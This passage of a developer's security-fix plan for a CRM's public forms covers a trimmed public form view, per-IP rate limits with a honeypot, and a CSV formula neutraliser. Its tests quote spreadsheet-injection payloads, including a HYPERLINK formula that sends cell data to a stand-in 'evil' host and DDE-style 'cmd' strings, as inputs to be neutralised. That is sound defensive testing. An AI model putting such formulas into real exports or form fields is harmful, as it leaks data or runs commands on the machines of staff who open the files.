  `npx vitest run tests/forms-postgres.test.ts -t "public shape"` → FAIL: keys include `draft`, `createdBy`, `config.placements` …

- [ ] **Step 3: Implementation** — in `forms-postgres.ts` import `safeFormRedirectUrl` from `@/lib/forms/redirect-url` (A2-7 already imports `normalizeFormRedirectUrl` from there; extend that import), then replace `getPublicForm` (lines 541-552) with:

```ts
// What a visitor's browser gets (SEC-13): the published fields and the settings the public
// renderer uses -- never the draft, who made the form, owner/visibility ids, placements or limits.
function publicFormView(form: ReturnType<typeof formatFormRecord>, fields: unknown[]) {
  const config = form.config as Record<string, any>;
  return {
    id: form.id,
    slug: form.slug,
    name: form.name,
    description: form.description,
    isActive: form.isActive,
    config: {
      fields,
      tabs: config.tabs,
      sections: config.sections,
      useMultiStep: config.useMultiStep,
      showSectionNames: config.showSectionNames,
      layoutColumns: config.layoutColumns,
      submitButtonText: config.submitButtonText ?? "Submit",
      successMessage: config.successMessage ?? null,
      redirectUrl: safeFormRedirectUrl(config.redirectUrl),
      theme: config.theme ?? "default",
      customCss: typeof config.customCss === "string" ? config.customCss : "",
    },
  };
}

export async function getPublicForm(identifier: string) {
  const form = await getPublicFormRow(identifier);
  if (!form) return null;
  // A public link for a tenant whose Forms module is off behaves like an unknown form (submission
  // is refused the same way in submitPublicForm).
  if (form.tenantId && !(await isFeatureEnabledForTenant(form.tenantId, "formBuilderEnabled"))) return null;
  const formatted = formatFormRecord(form, 0);
  let fields: unknown[] = Array.isArray(formatted.config?.fields) ? formatted.config.fields : [];
  if (form.tenantId && !(await isFeatureEnabledForTenant(form.tenantId, "opportunityEnabled"))) {
    fields = fields.filter((field: any) => field?.sourceModule !== "opportunity");
  }
  return publicFormView(formatted, fields);
}
```
(Undefined keys such as `tabs` on a single-page form are dropped by `NextResponse.json`, exactly as before.)

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/forms-postgres.test.ts` → pass.

- [ ] **Step 5: Verify**
  - `npx tsc --noEmit -p .` → no errors (the route and `crm.ts:1310` wrapper just pass the value through).
  - Manual: open `/f/<form id>` of a multi-tab form with custom CSS and a redirect → renders and redirects as before; `curl -s localhost:3000/api/public/forms/<id> | jq 'keys, (.config|keys)'` → only the keys above.

What existing workspaces will notice: nothing on the public page. Anyone who scraped the endpoint for drafts/ids no longer gets them.

---

### Task A2-10: Per-visitor limit, per-form ceiling, and an enforced honeypot  (fixes: SEC-13 — abuse controls, small parts)

**Why:** One bucket per form (default 10/hour) lets a single person block an admissions form for every applicant; the "Spam Protection" switch is stored but does nothing. Phase A: the form's "Rate limit" becomes **per visitor (IP) per hour**, a fixed per-form ceiling (2,000/hour) still stops floods, and with Spam Protection on (the default for every form) a hidden honeypot field marks form-filling bots — they get a normal success response, nothing is created, and the post is kept as a `SPAM` submission (the form stats already count `SPAM`, `getFormStatsForTenant` `forms-postgres.ts:983`). CAPTCHA/OTP stay in phase C (MH-6). The X-Forwarded-For value is trusted because Caddy is the only entry point and sets it (`clientIpFromRequest`, `src/lib/server/rate-limit.ts:144`).

**Files:**
- Modify `src/lib/repositories/forms-postgres.ts` — `submitPublicForm` (A2-5 version): signature, rate limit block, honeypot check.
- Modify `src/app/api/public/forms/[identifier]/submit/route.ts:12` (pass the IP).
- Modify `src/components/forms/public-form-renderer.tsx` (state near line 50; payload build near line 210-228; hidden field right after `<form …>` at line 297).
- Modify `src/components/forms/form-editor.tsx:1370-1386` (labels).
- Test: append to `tests/forms-public-submit.test.ts`.

**Interfaces:**
- Consumes: `FORM_HONEYPOT_FIELD` (A2-5, `src/lib/forms/form-answers.ts`), `clientIpFromRequest(request)`.
- Produces: `submitPublicForm(identifier: string, payload: Record<string, unknown>, meta: { ip?: string | null } = {})`; `export const FORM_SUBMIT_CEILING_PER_HOUR = 2000`. Rate-limit keys: `form-submit:<formId>:ip:<ip>` (limit = form's rateLimit, 1–1000) and `form-submit:<formId>` (limit 2,000), both 1-hour windows.

- [ ] **Step 1: Write the failing test** — append to `tests/forms-public-submit.test.ts`:

```ts
describe("public form abuse limits (SEC-13)", () => {
  it("counts each visitor IP against the form's limit, plus a per-form ceiling", async () => {
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    await submitPublicForm("form-1", { "lead.email": "student@example.com" }, { ip: "203.0.113.9" });
    expect(mocks.checkRateLimit).toHaveBeenCalledWith({ key: "form-submit:form-1:ip:203.0.113.9", limit: 10, windowSeconds: 3600 });
    expect(mocks.checkRateLimit).toHaveBeenCalledWith({ key: "form-submit:form-1", limit: 2000, windowSeconds: 3600 });
  });

  it("refuses a visitor over their limit before anything is written", async () => {
    mocks.checkRateLimit.mockImplementation(async ({ key }: { key: string }) => ({ allowed: !key.includes(":ip:"), remaining: 0, resetSeconds: 60 }));
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    await expect(submitPublicForm("form-1", { "lead.email": "student@example.com" }, { ip: "203.0.113.9" })).rejects.toThrow("RATE_LIMITED");
    expect(events).not.toContain("begin");
  });

  it("without a known IP only the per-form ceiling applies", async () => {
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    await submitPublicForm("form-1", { "lead.email": "student@example.com" }, { ip: "unknown" });
    expect(mocks.checkRateLimit).toHaveBeenCalledTimes(1);
    expect(mocks.checkRateLimit).toHaveBeenCalledWith({ key: "form-submit:form-1", limit: 2000, windowSeconds: 3600 });
  });

  it("spam protection on: a filled honeypot is kept as SPAM, makes no lead, and still looks successful", async () => {
    routeDb({ form: { ...FORM, spamProtection: true } });
    const { FORM_HONEYPOT_FIELD } = await import("@/lib/forms/form-answers");
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    const result = await submitPublicForm("form-1", { "lead.email": "bot@example.com", [FORM_HONEYPOT_FIELD]: "http://spam.example" }, { ip: "203.0.113.9" });

    expect(result).toEqual({ success: true, leadId: null, opportunityId: null, warnings: [] });
    expect(events).not.toContain("begin");
    const spam = db.execute.mock.calls.find((call) => String(call[0]).includes('insert into "FormSubmission"'));
    expect(String(spam![0])).toContain("'SPAM'");
  });

  it("spam protection off: the honeypot is ignored", async () => {
    routeDb({ form: { ...FORM, spamProtection: false } });
    const { FORM_HONEYPOT_FIELD } = await import("@/lib/forms/form-answers");
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    const result = await submitPublicForm("form-1", { "lead.email": "student@example.com", [FORM_HONEYPOT_FIELD]: "x" }, { ip: "203.0.113.9" });
    expect(result.leadId).toBe("lead-1");
  });

  it("the submit route passes the visitor's IP", async () => {
    const { readFileSync } = await import("node:fs");
    const source = readFileSync(`${process.cwd()}/src/app/api/public/forms/[identifier]/submit/route.ts`, "utf8");
    expect(source).toContain("clientIpFromRequest(request)");
  });
});
```

- [ ] **Step 2: Run it, expected failure**
  `npx vitest run tests/forms-public-submit.test.ts -t "abuse limits"` → FAIL: only the `form-submit:form-1` key with limit 10 is used; the honeypot post creates a lead.

- [ ] **Step 3: Implementation**

(a) `forms-postgres.ts` — extend the A2-5 import: `import { FORM_HONEYPOT_FIELD, formAnswersOnly, splitFormPayloadByModule } from "@/lib/forms/form-answers";`. Above `submitPublicForm` add:

```ts
// SEC-13: the form's "Rate limit" is per visitor (IP) per hour, so one person can't use the form up
// for everyone; this ceiling per form still caps a flood from many addresses.
export const FORM_SUBMIT_CEILING_PER_HOUR = 2000;

function honeypotFilled(value: unknown) {
  return typeof value === "string" ? value.trim() !== "" : value !== undefined && value !== null && value !== false;
}
```

Change the signature to `export async function submitPublicForm(identifier: string, payload: Record<string, unknown>, meta: { ip?: string | null } = {})` and replace the three lines from `const configuredRateLimit = …` through `if (!rateLimitResult.allowed) throw new Error("RATE_LIMITED");` plus the following `await assertFeatureEnabled(…)` with:

```ts
  const perVisitorLimit = Math.min(Math.max(Math.trunc(Number(form.config?.rateLimit)) || 10, 1), 1000);
  const ip = typeof meta.ip === "string" && meta.ip && meta.ip !== "unknown" ? meta.ip.slice(0, 64) : null;
  if (ip) {
    const visitor = await checkRateLimit({ key: `form-submit:${form.id}:ip:${ip}`, limit: perVisitorLimit, windowSeconds: 60 * 60 });
    if (!visitor.allowed) throw new Error("RATE_LIMITED");
  }
  const ceiling = await checkRateLimit({ key: `form-submit:${form.id}`, limit: FORM_SUBMIT_CEILING_PER_HOUR, windowSeconds: 60 * 60 });
  if (!ceiling.allowed) throw new Error("RATE_LIMITED");
  await assertFeatureEnabled(tenantId, "formBuilderEnabled");

  // SEC-13: with Spam Protection on (the default), a filled-in honeypot field means a form-filling
  // bot. Nothing is created; the post is kept as a SPAM submission for the form's stats, and the bot
  // gets the same answer a person would.
  if (form.config?.spamProtection !== false && honeypotFilled(payload[FORM_HONEYPOT_FIELD])) {
    await execute(
      `insert into "FormSubmission" (id, "tenantId", "formId", "leadId", "opportunityId", data, "utmParams", "ipAddress", "userAgent", referrer, status, "spamScore", "isDuplicate", "duplicateLeadId", "errorMessage")
       values ($1, $2, $3, null, null, $4, null, null, null, null, 'SPAM', 100, false, null, 'Honeypot field filled in')`,
      [randomUUID(), tenantId, form.id, { reason: "HONEYPOT" }],
    );
    return { success: true, leadId: null as string | null, opportunityId: null as string | null, warnings: [] as string[] };
  }
```

(b) `src/app/api/public/forms/[identifier]/submit/route.ts` — `import { clientIpFromRequest } from "@/lib/server/rate-limit";` and line 12 becomes `const result = await submitPublicForm(identifier, body, { ip: clientIpFromRequest(request) });`. Also change `src/lib/server/crm.ts:1314-1316` wrapper to forward the third argument:

```ts
export async function submitPublicForm(identifier: string, payload: Record<string, unknown>, meta: { ip?: string | null } = {}) {
  return pgForms.submitPublicForm(identifier, payload, meta);
}
```

(c) `src/components/forms/public-form-renderer.tsx`:
- import `import { FORM_HONEYPOT_FIELD } from "@/lib/forms/form-answers";`
- with the other `useState` hooks (near line 50): `const [honeypot, setHoneypot] = useState("");`
- in `handleSubmit`, after the UTM loop (before `payload._metadata = …`): `if (honeypot) payload[FORM_HONEYPOT_FIELD] = honeypot;`
- directly inside `<form onSubmit={handleSubmit} …>` (line 297), first child:

```tsx
                {/* Spam trap: hidden from people and screen readers; form-filling bots fill it in. */}
                <div aria-hidden="true" style={{ position: "absolute", left: "-10000px", top: "auto", width: 1, height: 1, overflow: "hidden" }}>
                    <label htmlFor={FORM_HONEYPOT_FIELD}>Leave this field empty</label>
                    <input id={FORM_HONEYPOT_FIELD} name={FORM_HONEYPOT_FIELD} type="text" tabIndex={-1} autoComplete="off" value={honeypot} onChange={(event) => setHoneypot(event.target.value)} />
                </div>
```

(d) `src/components/forms/form-editor.tsx` — after the "Spam Protection" switch label (line 1376) add `<p className="mt-1 text-xs text-muted-foreground">Quietly drops automated sign-ups using a hidden trap field.</p>`; change the label at line 1379 to `Rate limit per visitor (submissions per hour)`.

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/forms-public-submit.test.ts tests/forms-postgres.test.ts` → all pass (the A2-3/A2-5 tests call without `meta`, so only the ceiling key is used and `checkRateLimit` is mocked to allow).

- [ ] **Step 5: Verify**
  - `npx tsc --noEmit -p .`, `npm run lint:crm` → clean.
  - `npx tsx scripts/form-submit-side-effects-smoke.ts` → passes (no IP passed; ceiling only).
  - Manual with `REDIS_URL` set: submit a form 11 times from one browser within an hour → the 11th shows "This form is receiving too many submissions…"; from a second machine/IP it still works. In DevTools set the hidden `hp_website_url` input's value and submit → success screen, no lead created, the form's stats show 1 spam.

What existing workspaces will notice: an applicant can submit a form at most N times an hour (N = the form's existing "Rate limit", 10 by default) instead of all applicants together sharing N — so forms stop "closing" at busy times. Bots that fill every input stop creating leads (and stop triggering voice-bot calls).

---

### Task A2-11: Spreadsheet formula neutraliser for every CSV export  (fixes: SEC-15)

**Why:** A lead named `=HYPERLINK("https://evil/?d="&A2,"Open")` from a public form runs as a formula when an admissions officer opens an export in Excel. The main pipeline (`exports.ts:114-119`), custom-report CSV (`crm.ts:1449-1454`) and form-submission CSV (`forms-postgres.ts:1034-1059`, which also doesn't escape quotes in lead names) have no protection; payouts/partner-invoices have an inline copy that breaks negative numbers. One shared helper, used everywhere. XLSX is not affected: exceljs writes JS strings as text cells, never formulas — a test below pins that.

**Files:**
- Create `src/lib/csv-safe.ts`.
- Modify `src/lib/server/exports.ts:114-125` (`csvValue`; export `toCsv` for the test).
- Modify `src/lib/server/crm.ts:1449-1454` (`csvValue`).
- Modify `src/lib/repositories/forms-postgres.ts` — `exportFormSubmissionsForTenant` (original lines 1034-1059).
- Modify `src/lib/server/payouts.ts:851-855`, `src/lib/server/partner-invoices.ts:511-515` (replace inline `escapeCsv`), `src/lib/server/marketplace-diagnostics.ts:81-84` (`csvEscape`).
- Test: create `tests/csv-safe.test.ts`; append to `tests/export-formats.test.ts` and `tests/forms-postgres.test.ts`.

**Interfaces:**
- Produces: `neutralizeSpreadsheetFormula(text: string): string`; `csvQuotedCell(value: unknown): string` (always quoted, quotes doubled, neutralised); `toCsv(rows, timeZone)` now exported from `exports.ts`.

- [ ] **Step 1: Write the failing tests**

Create `tests/csv-safe.test.ts`:

```ts
import { describe, expect, it } from "vitest";
import { csvQuotedCell, neutralizeSpreadsheetFormula } from "@/lib/csv-safe";

describe("spreadsheet formula neutraliser (SEC-15)", () => {
  it.each([
    ['=HYPERLINK("https://evil/?d="&A2,"Open")', `'=HYPERLINK("https://evil/?d="&A2,"Open")`],
    ["+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0"],
    ["-2+3+cmd|' /C calc'!A0", "'-2+3+cmd|' /C calc'!A0"],
    ["@SUM(1,1)", "'@SUM(1,1)"],
    ["\t=1+1", "'\t=1+1"],
    ["\r=1+1", "'\r=1+1"],
  ])("neutralises %j", (input, expected) => {
    expect(neutralizeSpreadsheetFormula(input)).toBe(expected);
  });

  it.each(["-5", "+919876543210", "3.14", "-0.5", "1e5", "Asha", "", "a=b"])("leaves %j alone", (input) => {
    expect(neutralizeSpreadsheetFormula(input)).toBe(input);
  });

  it("quotes, escapes and neutralises a cell", () => {
    expect(csvQuotedCell('=1+"2"')).toBe(`"'=1+""2"""`);
    expect(csvQuotedCell(null)).toBe('""');
    expect(csvQuotedCell(-12.5)).toBe('"-12.5"');
  });
});
```

Append to `tests/export-formats.test.ts`:

```ts
describe("formula-looking text in exports (SEC-15)", () => {
  it("CSV: writes a formula-looking lead name as text, leaves numbers alone", async () => {
    const { toCsv } = await import("@/lib/server/exports");
    const csv = toCsv([{ name: '=HYPERLINK("https://evil/?d="&A2,"Open")', amount: -5 }], "UTC");
    expect(csv.split("\n")[1]).toBe(`"'=HYPERLINK(""https://evil/?d=""&A2,""Open"")",-5`);
  });

  it("XLSX: a formula-looking string stays a plain text cell", async () => {
    const { toXlsxBuffer } = await import("@/lib/server/exports");
    const buffer = await toXlsxBuffer([{ name: "=1+1" }], "UTC");
    const ExcelJS = (await import("exceljs")).default;
    const workbook = new ExcelJS.Workbook();
    await workbook.xlsx.load(buffer as any);
    const cell = workbook.getWorksheet("Report")!.getRow(2).getCell(1);
    expect(cell.type).toBe(ExcelJS.ValueType.String);
    expect(cell.value).toBe("=1+1");
  });
});
```

Append inside the top-level `describe` of `tests/forms-postgres.test.ts`:

```ts
  it("form submission CSV neutralises formula-looking text and escapes quotes (SEC-15)", async () => {
    queryOneMock.mockImplementation(async (sql: string) => (String(sql).includes("count(*)") ? { count: 1 } : null));
    queryMock.mockImplementation(async (sql: string) => {
      const text = String(sql);
      if (text.includes('from "FormSubmission"')) return [{ id: "s1", createdAt: "2026-01-01T00:00:00.000Z", status: "PROCESSED", spamScore: 0, data: { "lead.name": "=cmd" }, leadId: "lead-1" }];
      if (text.includes('from "Lead"')) return [{ id: "lead-1", name: '=HYPERLINK("x")', email: "a@b.in", status: "NEW" }];
      return [];
    });
    const { exportFormSubmissionsForTenant } = await import("@/lib/repositories/forms-postgres");
    const csv = await exportFormSubmissionsForTenant({ id: "admin-1", tenantId: "tenant-1" }, "form-1");
    const row = csv.split("\n")[1];
    expect(row).toContain(`"'=HYPERLINK(""x"")"`);
    expect(row).toContain(`"{""lead.name"":""=cmd""}"`);
  });
```

- [ ] **Step 2: Run them, expected failure**
  `npx vitest run tests/csv-safe.test.ts tests/export-formats.test.ts tests/forms-postgres.test.ts -t "SEC-15|neutraliser"` → module `@/lib/csv-safe` not found; `toCsv` is not exported; the form CSV row contains `"=HYPERLINK("x")"` (unescaped, not neutralised). The XLSX test should already pass — if it does **not** (cell type is Formula), also apply `neutralizeSpreadsheetFormula` to string values in `toXlsxBuffer` (`exports.ts:196`: `return typeof formatted === "object" ? JSON.stringify(formatted) : typeof formatted === "string" ? neutralizeSpreadsheetFormula(formatted) : formatted;`).

- [ ] **Step 3: Implementation**

(a) Create `src/lib/csv-safe.ts`:

```ts
// SEC-15: a spreadsheet treats a cell that starts with = + - @ (or a tab / carriage return) as a
// formula. Text from leads and form answers is written as text instead, by putting an apostrophe in
// front. Plain numbers ("-5", "+919876543210", "1e5") are left as they are.
const FORMULA_START = /^[=+\-@\t\r]/;
const PLAIN_NUMBER = /^[+-]?(\d+(\.\d*)?|\.\d+)([eE][+-]?\d+)?$/;

export function neutralizeSpreadsheetFormula(text: string): string {
  if (!FORMULA_START.test(text) || PLAIN_NUMBER.test(text)) return text;
  return `'${text}`;
}

// One CSV cell, always quoted.
export function csvQuotedCell(value: unknown): string {
  return `"${neutralizeSpreadsheetFormula(String(value ?? "")).replace(/"/g, '""')}"`;
}
```

(b) `src/lib/server/exports.ts` — import `{ neutralizeSpreadsheetFormula } from "@/lib/csv-safe"`; replace lines 114-125:

```ts
function csvValue(value: unknown, timeZone: string) {
  if (value === null || value === undefined) return "";
  const formattedValue = formatExportDateValue(value, timeZone);
  const text = neutralizeSpreadsheetFormula(typeof formattedValue === "object" ? JSON.stringify(formattedValue) : String(formattedValue));
  return /[",\n\r]/.test(text) ? `"${text.replace(/"/g, '""')}"` : text;
}

export function toCsv(rows: Record<string, unknown>[], timeZone: string) {
  if (!rows.length) return "";
  const headers = Object.keys(rows[0]);
  return [headers.join(","), ...rows.map((row) => headers.map((header) => csvValue(row[header], timeZone)).join(","))].join("\n");
}
```

(c) `src/lib/server/crm.ts` — import `{ csvQuotedCell } from "@/lib/csv-safe"`; replace `csvValue` at lines 1449-1454:

```ts
function csvValue(value: unknown, timeZone: string) {
  if (value === null || value === undefined) return "";
  const formattedValue = formatExportDateValue(value, timeZone);
  const normalized = Array.isArray(formattedValue) ? formattedValue.join("; ") : typeof formattedValue === "object" ? JSON.stringify(formattedValue) : String(formattedValue);
  return csvQuotedCell(normalized);
}
```

(d) `forms-postgres.ts` `exportFormSubmissionsForTenant` — import `{ csvQuotedCell } from "@/lib/csv-safe"`; in the row builder replace `JSON.stringify(item.data).replace(/"/g, '""'),` with `JSON.stringify(item.data),` and replace `.map((value) => \`"${String(value ?? "")}"\`)` with `.map(csvQuotedCell)`.

(e) `src/lib/server/payouts.ts:851-855` and `src/lib/server/partner-invoices.ts:511-515` — delete the local `const escapeCsv = (value: unknown) => { … };` and add `import { csvQuotedCell as escapeCsv } from "@/lib/csv-safe";` at the top (call sites stay unchanged).

(f) `src/lib/server/marketplace-diagnostics.ts:81-84` — import `neutralizeSpreadsheetFormula` and make `csvEscape`:

```ts
function csvEscape(value: unknown) {
  const text = neutralizeSpreadsheetFormula(value === null || value === undefined ? "" : String(value));
  return /[",\n\r]/.test(text) ? `"${text.replace(/"/g, '""')}"` : text;
}
```
(The only changes: the text is passed through `neutralizeSpreadsheetFormula`, and `\r` now also forces quoting.)

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/csv-safe.test.ts tests/export-formats.test.ts tests/forms-postgres.test.ts` → pass.

- [ ] **Step 5: Verify**
  - `npx vitest run tests/export-field-masking.test.ts tests/export-filter-grouping.test.ts tests/exports-audit-logging.test.ts tests/marketplace-diagnostics.test.ts tests/commission-ledger.test.ts` → pass.
  - `npx tsc --noEmit -p .`, `npm run lint:crm` → clean.
  - `/usr/bin/grep -rn "const escapeCsv\|replace(/\"/g, '\"\"')" src/lib/server src/lib/repositories` → only `csv-safe.ts`, `exports.ts` `csvValue`, `marketplace-diagnostics.ts` and the unrelated SQL identifier quoters (`module-lifecycle.ts`, `db/sql.ts`).

What existing workspaces will notice: in exports, text cells that begin with `=`, `+`, `-` or `@` (e.g. a phone typed as `+91 98765-43210`, or `-` used as a placeholder) now show a leading apostrophe when the CSV is opened in a text editor; Excel displays them as text. Payout statements no longer prefix negative amounts with `'`.

---
## Decisions needed from the owner

1. **Who may change a form (A2-8). Answered 2026-12-03 (owner decision 2): admins only.**
   > **Amended after owner decision 2:** workspace admins (Admin & Settings = Full, per A1-2) and platform admins are the only people who may create, edit, save drafts of, publish, discard, restore versions of, archive, restore or delete forms. The creator and roles with Forms = Full get nothing extra; partners never. Everyone else keeps read access (list, open, submissions, analytics, contextual fills). A2-8 implements this.

2. **Public "Update existing lead" mode (A2-5).** A public visitor proves nothing about owning an email.
   a) Fill blanks only for phone; update name/company/custom fields; never status/source (planned).
   b) Never change an existing lead from a public form — only attach the new submission/opportunity/activity to it.
   c) Keep overwriting answered fields, just not status/source.
   *Recommendation: (a) for phase A; real proof of ownership (email/phone OTP) is phase C (MH-6).*

3. **Redirect addresses (A2-7).**
   a) `https://` only, any domain (planned).
   b) `https://` only and on a per-workspace list of the institution's own domains (stops phishing redirects by a rogue form editor too).
   c) Also allow `http://`.
   *Recommendation: (a) now; (b) in phase C together with white-label domains.*

4. **Form leads are now actually assigned (A2-3).** Today they are silently left unassigned. After the fix the workspace's assignment rules apply to them.
   a) Apply assignment rules to form leads (planned; it's what the rules say).
   b) Add a per-form "Don't auto-assign" switch for institutions that triage form leads by hand.
   *Recommendation: (a); add (b) only if a launch customer asks. Tell the 2–3 launch customers before deploying.*

5. **Per-visitor limit default (A2-10).** Campus fairs put many applicants behind one Wi-Fi IP.
   a) Keep each form's existing number (10/hour per IP by default) (planned).
   b) Raise the default to 30/hour per IP for new forms and migrate existing forms still at 10.
   *Recommendation: (b) if a launch customer runs on-campus events; otherwise (a). Either way the per-form ceiling is 2,000/hour.*

## Risks / notes for the executor

- **A2-5 and A2-6 must be deployed together.** Between them, the contextual panel's fallback would post to the public endpoint without `_context` and create unlinked "Website Lead" leads.
- **Assignment now holds the rule's advisory lock until the form transaction commits** (`acquireRuleLock` in `distribution-engine.ts:428`). Submissions for the same rule are serialised for the few milliseconds the rest of the submission takes; this is intended (the cursor can no longer advance for a lead that was rolled back).
- **Savepoints inside the form transaction** (`bestEffortInTransaction`): any new best-effort write added later inside `writeFormSubmission` must use it too — a failed statement without a savepoint aborts the transaction and loses the enquiry.
- **`isModuleEnabledForTenant` gained an optional `client`.** Only `distributeRecord` passes it. `enqueueWebhookEvent` still checks `DATA_PLATFORM` without a client (a short extra pool read inside the transaction, as before for app-created leads); if `ENFORCE_TENANT_RLS` is turned on, that read has no tenant context in the public path — revisit with the RLS work.
- **Not converged (D1 follow-ups):** form leads still bypass `createLeadForTenant` (no idempotency key, no field-permission sanitising for contextual creates, `createdBy` null for public). Form-created opportunities still get no `OpportunityStageHistory` row and no NBA/attribution `CONVERSION` touch that `createOpportunityForTenant` writes. Worth a later task to route both through the repositories with a `unit`.
- **Existing tests:** `tests/forms-postgres.test.ts` lets the real automations/distribution/webhook code run against SQL mocks. If an import added by A2-3 (e.g. `marketplace-events`) needs a query the mocks don't answer, add a `vi.mock` for that module rather than loosening the code.
- **X-Forwarded-For trust (A2-10):** per-IP limits rely on Caddy setting the header (it is the only public entry, `deploy/vps/caddy/Caddyfile`). If the app is ever exposed directly, an attacker can rotate the header; the per-form ceiling still applies.
- **Honeypot is weak against scripted posts** (they never render the page). Per-IP limits are the real control in phase A; CAPTCHA/OTP are phase C. The voice-bot enquiry call is still placed for every accepted submission — the per-phone call cap belongs to the voice-bot section (SEC-21).
- **Public forms still share the CRM origin and CSP allows `'unsafe-inline'`.** A2-7 closes the `javascript:` path, but `customCss`/field HTML remain worth a review; the separate cookieless forms origin (SEC-2 "M" fix) is not in this section.
- **CSV apostrophes:** phones stored with spaces or dashes after a leading `+` (e.g. `+91 98765-43210`) will export as `'+91 98765-43210`. Plain `+919876543210` is untouched. Mention in release notes.
- **Migration 0153** only rewrites values that don't start with `https://`; it is idempotent and touches no schema. Rollback: none needed (blanked redirects can be re-entered in the builder).
- **Forms are admin-only (A2-8, decision 2).** Reps who built forms lose the ability to change them on deploy. List each workspace's forms whose `createdBy` is not an admin (`select f.name, u.email from "Form" f join "User" u on u.id = f."createdBy" join "Role" r on r.id = u."roleId" where not (r.permissions->'modules'->>'admin' = 'full')`) and tell the customer before deploy group 2. `ITEM_OWNER_OR_ADMIN` remains only for automations.
- The owner commits; no git steps are included. Each task ends with its own verify commands; run `npx tsc --noEmit -p .`, `npm run lint:crm`, `npm run test` and every `scripts/*form*-smoke.ts` once after the last task.
